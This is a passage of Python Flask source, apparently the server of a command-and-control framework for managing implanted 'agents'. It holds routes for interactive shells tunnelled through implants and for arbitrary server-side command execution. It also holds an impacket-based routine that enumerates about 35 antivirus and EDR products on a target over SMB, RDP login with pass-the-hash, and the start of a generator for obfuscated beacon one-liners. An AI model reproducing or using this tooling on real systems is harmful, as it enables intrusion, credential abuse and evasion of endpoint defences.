            out["channel"] = "closed"

        # The four states are read off the last tunnel task, not off
        # ownership. Owning a channel says a stop is owed one day; it does
        # not say one is on its way, and deriving `closing` from ownership
        # alone showed "closing" to an operator who had just clicked open
        # and whose start the beacon had refused.
        action = ((last.get("args") or "").strip() or "start") if last else ""
        if pending is not None:
            out["state"] = "closing" if action == "stop" else "waiting"
        elif out["channel"] == "open":
            out["state"] = "live"
        elif action == "stop":
            # A stop that has been answered. The agent's own report is what
            # ends this: once it says the child is gone, the channel is
            # closed and saying "closing" for ever would be the same kind of
            # overclaim in the other direction.
            out["state"] = "idle" if _opshell_tunnel_reported_gone(target) \
                else "closing"
        elif refusal:
            # The beacon refused the start. Not on its way anywhere, and
            # the reason is already in `reason`.
            out["state"] = "idle"
        elif action == "start":
            # Started, answered, and the relay has not shown a row yet --
            # unless the agent has since reported the child gone, which is
            # a start that died rather than one still arriving.
            # The pid from the start's own output: a report about an older
            # child must not be read as this one having died.
            out["state"] = "idle" if _opshell_tunnel_reported_gone(
                target, _opshell_started_pid(last)) else "waiting"
        if overdue_channel:
            # Whatever the state machine concluded about what was asked
            # for, nothing here has heard from the device.
            out["channel"] = "unknown"
            out["reason"] = reason
        return out

    def opshell_sweep():
        """Queue the stop for claims nobody is watching any more.

        Driven by whatever request arrives, because a view that is gone
        sends nothing. Brought forward from the next task: the routes were
        written against a lapse that nothing performed, so several paths I
        had argued were covered by it were covered by nothing.
        """
        claims = opshell_claims()
        if claims is None:
            return
        rows, reports, pending, settled = {}, {}, {}, {}
        # Only the agents this view owns a channel for. The first version
        # walked the whole fleet, and since a check-in now drives the sweep
        # that was one relay round trip per agent per check-in -- N agents
        # cost about N squared round trips an interval, nearly all of it on
        # agents that could not be swept at all.
        for agent_name in set(claims.owned()):
            row, _ = _opshell_endpoint_row(tunnel_supervisor, agent_name)
            rows[agent_name] = row
            reports[agent_name] = (
                _opshell_agent_reports_tunnel(agent_name)
                and not _opshell_report_is_stale_for(
                    agent_name, _opshell_last_tunnel(agent_name)))
            pending[agent_name] = _opshell_stop_in_flight(agent_name)
            settled[agent_name] = _opshell_stop_settled(
                agent_name, rows[agent_name])
        for agent_name in opshell.sweep(claims, list(agents), rows, reports,
                                        task_queues, history, _now(),
                                        time.time(), pending, settled,
                                        ):
            # The task id, so the line can be tied to the task. The
            # queue is read before the dispatcher can empty it.
            last_task = (task_queues.get(agent_name) or [{}])[-1]
            _log_event("TASK", "cmd=tunnel args=stop task_id=%s (operator "
                               "shell: no view is watching this channel "
                               "any more)" % last_task.get("id", "?"),
                       agent_id=agent_name)

    @app.route("/api/opshell/state", methods=["GET"])
    @require_auth
    def api_opshell_state():
        claims = opshell_claims()
        target = opshell_target()
        session_id = request.args.get("session")
        if claims is not None and target and session_id:
            # The caller's own session, and only that one. Beating every
            # registered session would let any open tab keep a dead tab's
            # claim alive for ever, and the lapse is what turns an
            # abandoned view into a queued stop.
            claims.beat(target, session_id)
        # After the beat, never before: a tab polling later than the grace
        # would otherwise lapse itself on the very request that proves it
        # is watching, and a hidden browser tab is throttled to about one
        # poll a minute, which is exactly that edge.
        opshell_sweep()
        return jsonify(opshell_state(session_id))

    @app.route("/api/opshell/open", methods=["POST"])
    @require_auth
    def api_opshell_open():
        body = _json_object()
        agent_name = _named(body.get("agent")) or _named(opshell_target())
        if not agent_name:
            return jsonify({"error": "choose a device first"}), 400
        if agent_name not in agents:
            return jsonify({"error": "no such agent",
                            "refused": agent_name[:64]}), 404
        claims = opshell_claims()
        if _opshell["record_error"]:
            # `opshell_claims()` first, on purpose: the error is filled in
            # lazily there, so checking the flag before calling it meant the
            # very first request after a restart sailed past this guard and
            # queued a start with nothing owning it.
            #
            # Refused rather than started: a channel raised now could not be
            # recorded, and an unrecorded channel is one nothing will ever
            # queue a stop for.
            return jsonify({"error": _opshell["record_error"]}), 409
        if tunnel_supervisor is None:
            return jsonify({"error": _TUNNEL_UNCONFIGURED}), 409

        state = tunnel_supervisor.status() or {}
        if state.get("state") != "running" and state.get("can_control"):
            # Allowed, and it costs the implant nothing: the tunnel server
            # is a process on this host. The configuration file is not
            # touched -- a missing shell port range is reported as a reason
            # by `opshell_state`, not fixed behind the operator's back.
            try:
                state = tunnel_supervisor.start() or \
                    tunnel_supervisor.status() or {}
            except Exception as exc:  # SupervisorError and anything under it
                logger.warning("opshell: could not start the tunnel server: "
                               "%s", exc)
                return jsonify({"error": "the tunnel server would not "
                                         "start: %s" % exc}), 409
        if state.get("shell_port_first") is None:
            return jsonify({"error": "the tunnel server has no shell port "
                                     "range configured, so it opens no "
                                     "shell port"}), 409

        opshell_remember(agent_name)
        # The claim before the task, in that order. `Claims.open` saves the
        # ownership record before it hands back a session, "so a channel is
        # never started on the strength of a record that was not saved" --
        # queueing first would mean a failed save left a start queued and
        # nothing owning it.
        # Whether this claim raises the channel or adopts one that is
        # already up, decided *before* the claim so the record says which.
        # Only a channel this view raised may be stopped: one child process
        # on the device serves both the SOCKS port and the shell port.
        row, _ = _opshell_endpoint_row(tunnel_supervisor, agent_name)
        raising = (row is None
                   and not _opshell_agent_reports_tunnel(agent_name)
                   and _tunnel_pending(agent_name) is None)
        session_id = claims.open(agent_name, raised=raising) \
            if claims is not None else None
        if raising:
            # Not idempotent by itself: a second open while a start is
            # outstanding must not queue another one.
            opshell_queue(agent_name, "start")
        answer = opshell_state()
        answer["session"] = session_id
        return jsonify(answer)

    @app.route("/api/opshell/close", methods=["POST"])
    @require_auth
    def api_opshell_close():
        body = _json_object()
        target = _named(body.get("agent")) or _named(opshell_target())
        if not target:
            return jsonify({"error": "nothing is open"}), 404
        session_id = body.get("session")
        if not session_id:
            # Refused rather than treated as the last session. Without the
            # id there is nothing to decrement, and assuming "last" let one
            # tab's close queue a stop under another tab's live stream.
            return jsonify({"error": "session is required: close the "
                                     "session that open or stream gave "
                                     "you"}), 400
        claims = opshell_claims()
        if claims is None:
            # The ownership record is damaged, so this server cannot tell
            # whose channel this is. `end_session` would read "no claims"
            # as "that was the last session" and queue a stop under every
            # other tab's stream. The bridge is still closed, because
            # closing what this request names is always safe.
            bridge = opshell_bridges.pop(session_id, None)
            if bridge is not None:
                bridge.close()
            return jsonify({"error": _opshell["record_error"]}), 409
        bridge = opshell_bridges.pop(session_id, None)
        if bridge is not None:
            bridge.close()
        row, _ = _opshell_endpoint_row(tunnel_supervisor, target)
        # One decision, in one place: `opshell.end_session` closes the
        # session and, when it was the last, either queues the stop or says
        # why it is still owed. Four callers used to decide this with
        # different knowledge, and that is what produced two rounds of
        # findings.
        queued, _last, why = opshell.end_session(
            claims, target, session_id, row,
            _opshell_agent_reports_tunnel(target), task_queues, history,
            _now())
        if queued:
            _log_event("TASK", "cmd=tunnel args=stop (operator shell, "
                               "last session closed)", agent_id=target)
        answer = opshell_state()
        if not queued and why:
            answer["reason"] = why
        return jsonify(answer)

    @app.route("/api/opshell/stream", methods=["GET"])
    @require_auth
    def api_opshell_stream():
        target = opshell_target()
        if not target or target not in agents:
            return jsonify({"error": "nothing is open"}), 404
        row, _ = _opshell_endpoint_row(tunnel_supervisor, target)
        if row is None or not row.get("shell_port"):
            return jsonify({"error": "no shell port on this endpoint"}), 409
        claims = opshell_claims()
        asked_first = request.args.get("session")
        if claims is None or not (asked_first
                                  and claims.holds(target, asked_first)):
            # Checked before the dial, not after: a request that is going
            # to be refused must not have sent the password, taken one of
            # the port's four slots and possibly opened a transcript at the
            # far end first.
            return jsonify({"error": "open a session first: /api/opshell/"
                                     "open hands back the session this "
                                     "stream attaches to"}), 400
        bridge = opshell.Bridge(row["shell_port"], row.get("shell_password")
                                or "", _as_int(request.args.get("cols"),
                                               SHELL_DEFAULT_COLS),
                                _as_int(request.args.get("rows"),
                                        SHELL_DEFAULT_ROWS))
        try:
            bridge.connect()
        except OSError as exc:
            # A failed connect leaves the bridge closed; a retry needs a
            # new one, which the next request makes.
            return jsonify({"error": "could not attach: %s"
                                     % type(exc).__name__}), 502

        # Borrowed, never created. The stream used to open a claim of its
        # own when none was handed in, and then its cleanup had to decide
        # whether the claim was "its" -- a flag that cannot survive the
        # session changing hands, which is what a reconnect is. One creator
        # (`/open`), one releaser (`/close` or the lapse), and the stream
        # attaches a bridge to a session that already exists.
        # Checked before the dial, above. `claims is None` means the
        # ownership record is damaged, and the first version invented a
        # session there -- which put the whole record-error mode outside
        # the model: any tab's `/close` then counted as the last and
        # stopped a channel under every other tab's stream.
        session_id = asked_first
        opshell_bridges[session_id] = bridge

        def cleanup():
            # The bridge, and nothing else. The claim belongs to whoever
            # opened it; releasing it here is what lost an owed stop.
            if opshell_bridges.get(session_id) is bridge:
                del opshell_bridges[session_id]
            bridge.close()

        def pump():
            try:
                while True:
                    if opshell_bridges.get(session_id) is not bridge:
                        return
                    if claims is not None and \
                            not claims.holds(target, session_id):
                        # The claim lapsed: the browser stopped asking. Let
                        # go of the thread and the shell port's slot rather
                        # than waiting for the shell to print something.
                        return
                    try:
                        chunk = bridge.read(timeout=_OPSHELL_READ_TIMEOUT)
                    except socket.timeout:
                        # A quiet peer, not a finished one. Only b"" ends
                        # the stream.
                        continue
                    except OSError as exc:
                        # The tunnel went, rather than the shell exiting.
                        # `Bridge.read` draws that distinction on purpose --
                        # "a shell that exited and a tunnel that was lost
                        # are not the same news" -- and catching only the
                        # timeout threw it away: a reset raised out of the
                        # generator and aborted the chunked response
                        # mid-flight, so the browser saw a truncated body
                        # and printed the same "session ended" that an
                        # orderly `exit` prints.
                        logger.info("opshell: stream %s lost its tunnel: %s",
                                    session_id, exc)
                        yield (b"\r\n\x1b[2m-- the tunnel was lost (%s). "
                               b"The channel's shutdown is still owed and is "
                               b"queued at the next check-in. --\x1b[0m\r\n"
                               % str(exc).encode("utf-8", "replace"))
                        return
                    if not chunk:
                        return
                    yield chunk
            finally:
                cleanup()

        answer = Response(pump(), mimetype="application/octet-stream",
                          direct_passthrough=True)
        # `finally` in the generator covers a stream that ran; this covers
        # one that never started -- a HEAD request, or a client gone before
        # the first chunk -- which would otherwise hold a bridge and a
        # counted session with nothing to end them.
        answer.call_on_close(cleanup)
        answer.headers["X-Opshell-Session"] = session_id
        answer.headers["X-Opshell-Geometry"] = "%dx%d" % bridge.geometry
        return answer

    @app.route("/api/opshell/keys", methods=["POST"])
    @require_auth
    def api_opshell_keys():
        body = _json_object()
        # The ceiling before the lookup: it is the cheaper check, and it is
        # the one that stops a request holding a worker thread.
        raw = body.get("data") or ""
        if not isinstance(raw, str):
            # The ceiling below introduced this: `len()` on a number raises
            # TypeError, which Flask turns into 500, where the base64
            # decode's `except Exception` had answered 400.
            return jsonify({"error": "data must be base64"}), 400
        if len(raw) > _OPSHELL_MAX_KEYS:
            # A ceiling above any paste a person makes, below anything that
            # could hold a worker thread for the whole write timeout. No
            # ceiling at all meant one request could occupy a thread for
            # 15 seconds.
            return jsonify({"error": "that is more than one write's worth of "
                                     "keystrokes"}), 413
        bridge = opshell_bridges.get(body.get("session"))
        if bridge is None:
            return jsonify({"error": "no such session"}), 404
        try:
            data = base64.b64decode(raw)
        except Exception:
            return jsonify({"error": "data must be base64"}), 400
        try:
            bridge.write(data)
        except OSError as exc:
            # Not fatal on its own: two of the far end's refusals are
            # written from its accept loop before any prompt, so a bridge
            # that was never accepted is holding text the operator needs to
            # read. The stream carries it; this answer says so instead of
            # reporting a broken pipe as the whole story.
            if not bridge.accepted:
                return jsonify({"refused": True,
                                "detail": "the shell port refused this "
                                          "session; its reason is on the "
                                          "stream"}), 409
            return jsonify({"error": type(exc).__name__}), 502
        return jsonify({"written": len(data)})

    @app.route("/api/server/exec", methods=["POST"])
    @require_auth
    def api_server_exec():
        body = _json_object()
        tool = body.get("tool", "custom")
        origin = body.get("origin", "operator")
        timeout = body.get("timeout", 300)
        if "argv" in body and "cmd" in body:
            return jsonify({"error": "give argv or cmd, not both"}), 400
        argv = body.get("argv")
        cmd = body.get("cmd", "")
        if argv is not None:
            if (not isinstance(argv, list) or not argv
                    or not all(isinstance(a, str) and a for a in argv)):
                return jsonify({"error": "argv must be a non-empty list of strings"}), 400
            shown = " ".join(argv)
        else:
            if not cmd or not isinstance(cmd, str):
                return jsonify({"error": "no command"}), 400
            shown = cmd
        if origin not in TASK_LANES:
            return jsonify({"error": f"origin must be one of {list(TASK_LANES)}"}), 400
        if isinstance(timeout, bool) or not isinstance(timeout, int) or timeout <= 0:
            return jsonify({"error": "timeout must be a positive integer"}), 400
        who = "" if origin == "operator" else f" [{origin}]"
        _log_event("TOOL", f"Executing server-side{who}: {tool} → {shown[:120]}")
        run_id, run = _start_run(tool, origin)
        t = threading.Thread(
            target=_run_server_cmd,
            args=(run, argv if argv is not None else cmd, timeout, argv is None),
            daemon=True,
        )
        t.start()
        return jsonify({"status": "started", "run_id": run_id, "tool": tool})

    @app.route("/api/server/exec/result", methods=["GET"])
    @require_auth
    def api_server_exec_result():
        with tool_runs_lock:
            runs = list(tool_runs.values())
        for run in reversed(runs):
            if run["origin"] == "operator":
                return jsonify(_run_view(run))
        return jsonify({"status": "idle", "output": "", "tool": "",
                        "origin": "operator", "truncated": False})

    @app.route("/api/server/exec/result/<run_id>", methods=["GET"])
    @require_auth
    def api_server_exec_run_result(run_id):
        run = tool_runs.get(run_id)
        if run is None:
            return jsonify({"error": "not found"}), 404
        return jsonify(_run_view(run))

    # ── AV/EDR enumeration via SMB (based on NXC enum_av) ──

    AV_PRODUCTS = [
        {"name":"Acronis Cyber Protect","services":["AcronisActiveProtectionService"],"pipes":[]},
        {"name":"Avast / AVG","services":["AvastWscReporter","aswbIDSAgent","AVGWscReporter","avgbIDSAgent"],"pipes":["aswCallbackPipe*","avgCallbackPipe*"]},
        {"name":"Bitdefender","services":["bdredline_agent","BDAuxSrv","UPDATESRV","VSSERV","bdredline","EPRedline","EPUpdateService","EPSecurityService","EPProtectedService","EPIntegrationService"],"pipes":["etw_sensor_pipe_ppl","local\\msgbus\\bd.process.broker.pipe"]},
        {"name":"Carbon Black","services":["Parity","CbDefense","CbDefenseSensor"],"pipes":["CarbonBlack.Sensor.*"]},
        {"name":"Check Point","services":["CPDA","vsmon","CPFileAnlyz","EPClientUIService"],"pipes":[]},
        {"name":"Cortex XDR","services":["xdrhealth","cyserver"],"pipes":[]},
        {"name":"CrowdStrike Falcon","services":["CSFalconService"],"pipes":["CrowdStrike\\{*"]},
        {"name":"Cybereason","services":["CybereasonActiveProbe","CybereasonCRS","CybereasonBlocki"],"pipes":["CybereasonAPConsoleMinionHostIpc_*"]},
        {"name":"Cynet","services":["CynetLauncher"],"pipes":[]},
        {"name":"Cylance","services":["CylanceSvc"],"pipes":[]},
        {"name":"Elastic EDR","services":["Elastic Agent","ElasticEndpoint"],"pipes":["ElasticEndpointServiceComms-*","elastic-agent-system"]},
        {"name":"ESET","services":["ekm","epfw","epfwlwf","epfwwfp","EraAgentSvc","ERAAgent","efwd","ehttpsrv"],"pipes":["nod_scriptmon_pipe"]},
        {"name":"FortiClient","services":["FA_Scheduler","FCT_SecSvr"],"pipes":["FortiClient_DBLogDaemon","FC_*"]},
        {"name":"FortiEDR","services":["FortiEDR Collector Service"],"pipes":[]},
        {"name":"G DATA","services":["AVKWCtl","AVKProxy","GDScan"],"pipes":["exploitProtectionIPC"]},
        {"name":"HarfangLab EDR","services":["hurukai","Hurukai agent","HarfangLab Hurukai agent","hurukai-av","hurukai-ui"],"pipes":["hurukai-control","hurukai-servicing","hurukai-amsi"]},
        {"name":"Kaspersky","services":["kavfsslp","KAVFS","KAVFSGT","klnagent","AVP"],"pipes":["Exploit_Blocker"]},
        {"name":"Malwarebytes","services":["MBAMService","MBEndpointAgent"],"pipes":["MBLG","MBEA2_R","MBEA2_W"]},
        {"name":"Panda / WatchGuard","services":["PandaAetherAgent","PSUAService","NanoServiceMain"],"pipes":["NNS_API_IPC_SRV_ENDPOINT","PSANMSrvcPpal"]},
        {"name":"Rapid7 InsightAgent","services":["ir_agent"],"pipes":[]},
        {"name":"SentinelOne","services":["SentinelAgent","SentinelStaticEngine","LogProcessorService"],"pipes":["SentinelAgentWorkerCert.*","DFIScanner.Etw.*","DFIScanner.Inline.*"]},
        {"name":"Sophos Intercept X","services":["SntpService","Sophos Endpoint Defense Service","Sophos File Scanner Service","Sophos Health Service","Sophos Live Query","Sophos Managed Threat Response","Sophos MCS Agent","Sophos MCS Client","Sophos System Protection Service"],"pipes":["SophosUI","SophosEventStore","sophos_deviceencryption","sophoslivequery_*"]},
        {"name":"Symantec SEP","services":["SepMasterService","SepScanService","SNAC"],"pipes":[]},
        {"name":"Tanium","services":["TaniumClient","TaniumCX"],"pipes":[]},
        {"name":"Trellix / McAfee","services":["McAfee Endpoint Security Platform Service","mfemactl","mfemms","mfefire","masvc","macmnsvc","mfetp","mfewc","mfeaack"],"pipes":["TrellixEDR_Pipe_*","mfemactl_*","McAfeeAgent_Pipe_*"]},
        {"name":"Trend Micro","services":["Trend Micro Endpoint Basecamp","TMBMServer","Trend Micro Web Service Communicator","TMiACAgentSvc","CETASvc","iVPAgent","ds_agent","ds_monitor","ds_notifier"],"pipes":["IPC_XBC_XBC_AGENT_PIPE_*","OIPC_LWCS_PIPE_*"]},
        {"name":"Wazuh","services":["WazuhSvc","wazuh-agent"],"pipes":[]},
        {"name":"Windows Defender","services":["WinDefend","Sense","WdNisSvc"],"pipes":[]},
        {"name":"Windows Defender ATP","services":["Sense"],"pipes":[]},
        {"name":"WithSecure / F-Secure","services":["fsdevcon","fshoster","fsnethoster","fsulhoster","fsulnethoster","fsulprothoster","wsulavprohoster"],"pipes":["FS_CCFIPC_*"]},
        {"name":"Qualys","services":["QualysAgent"],"pipes":[]},
        {"name":"Ivanti Security","services":["STAgent$Shavlik Protect","STDispatch$Shavlik Protect"],"pipes":[]},
        {"name":"Splunk","services":["SplunkForwarder","splunkd"],"pipes":[]},
        {"name":"Sysmon","services":["Sysmon","Sysmon64"],"pipes":[]},
        {"name":"osquery","services":["osqueryd"],"pipes":[]},
    ]

    def _run_av_enum(run, target, username, password, domain, use_hash):
        try:
            from impacket.smbconnection import SMBConnection
            from impacket.dcerpc.v5 import transport, lsat, lsad, scmr
            from impacket.dcerpc.v5.dtypes import NULL, MAXIMUM_ALLOWED, RPC_UNICODE_STRING
            import fnmatch as _fnmatch

            lmhash, nthash = "", ""
            if use_hash and password:
                if ":" in password:
                    lmhash, nthash = password.split(":", 1)
                else:
                    nthash = password
                password = ""

            lines = []
            lines.append(f"Target: {target}")
            lines.append(f"Auth:   {domain}\\{username}")
            lines.append("")

            smb = SMBConnection(target, target, timeout=10)
            if use_hash:
                smb.login(username, "", domain, lmhash, nthash)
            else:
                smb.login(username, password, domain)
            lines.append(f"[+] Connected to {target} (OS: {smb.getServerOS()})")
            lines.append("")

            # Method 1: LsarLookupNames (no admin needed)
            lines.append("=" * 60)
            lines.append("SERVICE DETECTION (LsarLookupNames - unprivileged)")
            lines.append("=" * 60)
            found_services = {}
            try:
                rpctransport = transport.SMBTransport(
                    target, filename="\\lsarpc", smb_connection=smb
                )
                dce = rpctransport.get_dce_rpc()
                dce.connect()
                dce.bind(lsat.MSRPC_UUID_LSAT)

                req = lsad.LsarOpenPolicy2()
                req["SystemName"] = NULL
                req["ObjectAttributes"]["RootDirectory"] = NULL
                req["ObjectAttributes"]["ObjectName"] = NULL
                req["ObjectAttributes"]["SecurityDescriptor"] = NULL
                req["ObjectAttributes"]["SecurityQualityOfService"] = NULL
                req["DesiredAccess"] = (
                    MAXIMUM_ALLOWED | lsat.POLICY_LOOKUP_NAMES
                )
                resp = dce.request(req)
                policy_handle = resp["PolicyHandle"]

                for product in AV_PRODUCTS:
                    for svc_name in product["services"]:
                        try:
                            req2 = lsat.LsarLookupNames()
                            req2["PolicyHandle"] = policy_handle
                            req2["Count"] = 1
                            name_entry = RPC_UNICODE_STRING()
                            name_entry["Data"] = f"NT Service\\{svc_name}"
                            req2["Names"].append(name_entry)
                            req2["TranslatedSids"]["Sids"] = NULL
                            req2["LookupLevel"] = (
                                lsat.LSAP_LOOKUP_LEVEL.LsapLookupWksta
                            )
                            dce.request(req2)
                            found_services.setdefault(
                                product["name"], []
                            ).append(svc_name)
                        except Exception:
                            pass
                dce.disconnect()
            except Exception as e:
                lines.append(f"[!] LsarLookupNames failed: {e}")

            if found_services:
                for prod_name, svcs in found_services.items():
                    lines.append(
                        f"  [+] {prod_name} INSTALLED "
                        f"({', '.join(svcs)})"
                    )
            else:
                lines.append("  [-] No services detected via LSA")
            lines.append("")

            # Method 2: Named pipe detection
            lines.append("=" * 60)
            lines.append("PIPE DETECTION (IPC$ enumeration)")
            lines.append("=" * 60)
            found_pipes = {}
            try:
                ipc_files = smb.listPath("IPC$", "\\*")
                pipe_names = [f.get_longname() for f in ipc_files]
                for product in AV_PRODUCTS:
                    for pipe_pattern in product["pipes"]:
                        for pn in pipe_names:
                            if _fnmatch.fnmatch(pn, pipe_pattern):
                                found_pipes.setdefault(
                                    product["name"], []
                                ).append(pn)
                                break
            except Exception as e:
                lines.append(f"[!] Pipe enumeration failed: {e}")

            if found_pipes:
                for prod_name, pipes in found_pipes.items():
                    status = "INSTALLED and RUNNING" if prod_name in found_services else "RUNNING"
                    lines.append(
                        f"  [+] {prod_name} {status} "
                        f"(pipes: {', '.join(pipes[:3])})"
                    )
            else:
                lines.append("  [-] No known pipes detected")
            lines.append("")

            # Method 3: Service Manager (needs higher privs)
            lines.append("=" * 60)
            lines.append("SERVICE MANAGER (SCM - may need admin)")
            lines.append("=" * 60)
            scm_found = {}
            try:
                rpctransport2 = transport.SMBTransport(
                    target, filename="\\svcctl", smb_connection=smb
                )
                dce2 = rpctransport2.get_dce_rpc()
                dce2.connect()
                dce2.bind(scmr.MSRPC_UUID_SCMR)
                scm_handle = scmr.hROpenSCManagerW(dce2)["lpScHandle"]

                for product in AV_PRODUCTS:
                    for svc_name in product["services"]:
                        try:
                            svc_handle = scmr.hROpenServiceW(
                                dce2, scm_handle, svc_name
                            )["lpServiceHandle"]
                            svc_status = scmr.hRQueryServiceStatus(
                                dce2, svc_handle
                            )
                            state = svc_status["lpServiceStatus"][
                                "dwCurrentState"
                            ]
                            state_str = {
                                1: "STOPPED", 2: "START_PENDING",
                                3: "STOP_PENDING", 4: "RUNNING",
                                5: "CONTINUE_PENDING", 6: "PAUSE_PENDING",
                                7: "PAUSED",
                            }.get(state, f"UNKNOWN({state})")
                            scm_found.setdefault(
                                product["name"], []
                            ).append((svc_name, state_str))
                            scmr.hRCloseServiceHandle(dce2, svc_handle)
                        except Exception:
                            pass
                scmr.hRCloseServiceHandle(dce2, scm_handle)
                dce2.disconnect()
            except Exception as e:
                lines.append(f"  [!] SCM access failed: {e}")

            if scm_found:
                for prod_name, svcs in scm_found.items():
                    for svc_name, state_str in svcs:
                        lines.append(
                            f"  [+] {prod_name}: {svc_name} → {state_str}"
                        )
            else:
                if not found_services and not found_pipes:
                    lines.append("  [-] No AV/EDR services found via SCM")
            lines.append("")

            # Summary
            all_found = set(found_services.keys()) | set(found_pipes.keys()) | set(scm_found.keys())
            lines.append("=" * 60)
            lines.append("SUMMARY")
            lines.append("=" * 60)
            if all_found:
                for prod in sorted(all_found):
                    markers = []
                    if prod in found_services:
                        markers.append("service")
                    if prod in found_pipes:
                        markers.append("pipe")
                    if prod in scm_found:
                        states = [s for _, s in scm_found[prod]]
                        markers.append(
                            "SCM:" + ",".join(set(states))
                        )
                    lines.append(
                        f"  🛡️  {prod} [{' | '.join(markers)}]"
                    )
                lines.append(f"\n  {len(all_found)} security product(s) detected on {target}")
            else:
                lines.append("  No endpoint protection detected (clean target)")

            smb.logoff()
            _finish_run(run, "\n".join(lines), "ok")
            _log_event("TOOL", f"AV enum on {target}: {len(all_found)} products found")

        except Exception as e:
            _finish_run(run, f"[!] AV enumeration failed: {e}", "error")

    @app.route("/api/server/avenum", methods=["POST"])
    @require_auth
    def api_server_avenum():
        body = _json_object()
        target = body.get("target", "")
        username = body.get("username", "")
        password = body.get("password", "")
        domain = body.get("domain", ".")
        use_hash = body.get("use_hash", False)
        if not target:
            return jsonify({"error": "target required"}), 400
        _log_event("TOOL", f"AV enum started on {target}")
        _, run = _start_run("avenum", "operator")
        t = threading.Thread(
            target=_run_av_enum,
            args=(run, target, username, password, domain, use_hash),
            daemon=True,
        )
        t.start()
        return jsonify({"status": "started", "target": target})

    # ── Remote Desktop (xfreerdp / VNC viewer) — runs on Teamserver ──

    @app.route("/api/server/rdp", methods=["POST"])
    @require_auth
    def api_server_rdp():
        body = _json_object()
        target = body.get("target", "").strip()
        mode = body.get("mode", "xfreerdp")
        username = body.get("username", "").strip()
        password = body.get("password", "").strip()
        domain = body.get("domain", ".").strip()
        use_hash = body.get("use_hash", False)
        port = body.get("port", "")
        fullscreen = body.get("fullscreen", False)
        ignore_cert = body.get("ignore_cert", True)

        if not target:
            return jsonify({"error": "target required"}), 400

        # The directory holding a generated VNC password file, removed when
        # the viewer exits. None on every other path.
        scratch = None

        if mode == "xfreerdp":
            # Looked up, not assumed. freerdp2 ships `xfreerdp` and
            # freerdp3 ships `xfreerdp3`; this used to hardcode the former,
            # so moving the image's Debian base -- which happened once
            # already, unnoticed -- would leave the RDP button failing at
            # runtime for an operator to discover. The VNC branch below
            # has always probed its viewer names; this now matches it.
            client = next(
                (name for name in ("xfreerdp", "xfreerdp3")
                 if shutil.which(name)), None)
            if client is None:
                return jsonify({"error": "No RDP client found (install "
                                         "freerdp2-x11 or freerdp3-x11)"}), 400
            cmd_parts = [client]
            cmd_parts.append(f"/v:{target}")
            if port:
                cmd_parts.append(f"/port:{port}")
            if domain and domain != ".":
                cmd_parts.append(f"/d:{domain}")
            if username:
                cmd_parts.append(f"/u:{username}")
            # Still on the command line, and therefore still visible in
            # the process table to every user on this host: xfreerdp takes
            # the password as `/p:` or `/pth:` and offers no way to read it
            # from standard input. The VNC branch below does, and uses it.
            if use_hash and password:
                cmd_parts.append(f"/pth:{password}")
            elif password:
                cmd_parts.append(f"/p:{password}")
            if fullscreen:
                cmd_parts.append("/f")
            else:
                cmd_parts.append("/dynamic-resolution")
            if ignore_cert:
                cmd_parts.append("/cert-ignore")
            cmd_parts.append("/sec:nla")
            cmd_parts.append("+clipboard")

        elif mode == "vnc":
            cmd_parts = []
            vnc_target = f"{target}:{port}" if port else target
            for viewer in ("vncviewer", "xvncviewer", "tigervnc",
                           "xtigervncviewer"):
                # `shutil.which`, not `subprocess.run(["which", ...])`: one
                # process per candidate viewer for a question the standard
                # library answers, and the RDP branch above already does it
                # this way.
                if shutil.which(viewer) is None:
                    continue
                cmd_parts = [viewer, vnc_target]
                if password:
                    try:
                        pass_file = _vnc_password_file(password)
                    except (OSError, subprocess.SubprocessError) as exc:
                        logger.error("vncpasswd failed: %s", exc)
                        return jsonify({"error": "vncpasswd failed; install "
                                                 "tigervnc-common"}), 400
                    scratch = str(pass_file.parent)
                    cmd_parts.extend(["-passwd", str(pass_file)])
                if fullscreen:
                    cmd_parts.append("-fullscreen")
                break
            if not cmd_parts:
                return jsonify({"error": "No VNC viewer found (install tigervnc-viewer or tightvncviewer)"}), 400

        else:
            return jsonify({"error": f"Unknown mode: {mode}"}), 400

        _log_event("TOOL", f"RDP/VNC session: {mode} → {target} (user={username or 'none'})")

        def _launch_rdp():
            # No shell. This used to join `cmd_parts` into a string and give
            # it to `Popen(..., shell=True)`, so a `;`, a `$(...)` or a
            # backtick in any field of the request -- target, username,
            # domain, port -- was a command on the C2 host. The list has
            # always existed; only the join was the defect.
            try:
                process = subprocess.Popen(
                    cmd_parts,
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    start_new_session=True,
                )
            except Exception as e:
                logger.error("Failed to launch %s: %s", mode, e)
                _drop_scratch(scratch)
                return
            if scratch is None:
                return
            # The viewer holds the file open only while it starts, but
            # waiting is the one moment this process knows the secret is no
            # longer needed. `/tmp/.vnc_pass_*` used to be left behind for
            # ever, and `vncpasswd` turns its contents back into the real
            # password.
            try:
                process.wait()
            finally:
                _drop_scratch(scratch)

        t = threading.Thread(target=_launch_rdp, daemon=True)
        t.start()
        return jsonify({
            "status": "launched",
            "mode": mode,
            "target": target,
            # Quoted for a person reading the operator page, not for a
            # shell: nothing runs this string any more, and `shlex.join`
            # makes a hostile field visible as one argument rather than
            # reading like something safe to paste.
            "cmd": shlex.join(cmd_parts),
        })

    # ── Beacon generator (obfuscated one-liner) ──

    @app.route("/api/server/beacon-gen", methods=["POST"])
    @require_auth
    def api_beacon_gen():
        import random as _r, string
        body = _json_object()
        c2_url = body.get("c2_url", "").strip()
        enc_key = body.get("enc_key", "").strip()
        interval = int(body.get("interval", 300))
        jitter = int(body.get("jitter", 20))
        layers = max(1, min(int(body.get("layers", 3)), 6))
        protocols = body.get("protocols", {})
        if not protocols:
            if not c2_url:
                return jsonify({"error": "c2_url required"}), 400
            protocols = {"https": {"enabled": True, "callback_url": c2_url, "verify_ssl": False}}
        if not enc_key:
            enc_key = base64.b64encode(crypto._key).decode()

        beacon_path = Path(__file__).parent / "beacon.py"
        if not beacon_path.exists():
            return jsonify({"error": "beacon.py not found"}), 500
        src = beacon_path.read_text(encoding="utf-8")

        # Before anything is registered. A drop list that could not be
        # verified on the target is a refusal, and a refusal raised after
        # `_beacon_gen_config` has minted a PSK would leave a credential
        # in the store that no artifact holds.
        try:
            drops = drop_list(body.get("drops"))
        except ValueError as exc:
            return jsonify({"error": str(exc)}), 400

        try:
            gen_cfg = _beacon_gen_config(body, protocols, c2_url, data_dir)
        except ValueError as exc:
            return jsonify({"error": str(exc)}), 400
        except RuntimeError as exc:
            return jsonify({"error": str(exc)}), 500
        config_block = _beacon_config_block(gen_cfg, interval, jitter, enc_key)

        payload = src + "\n" + config_block

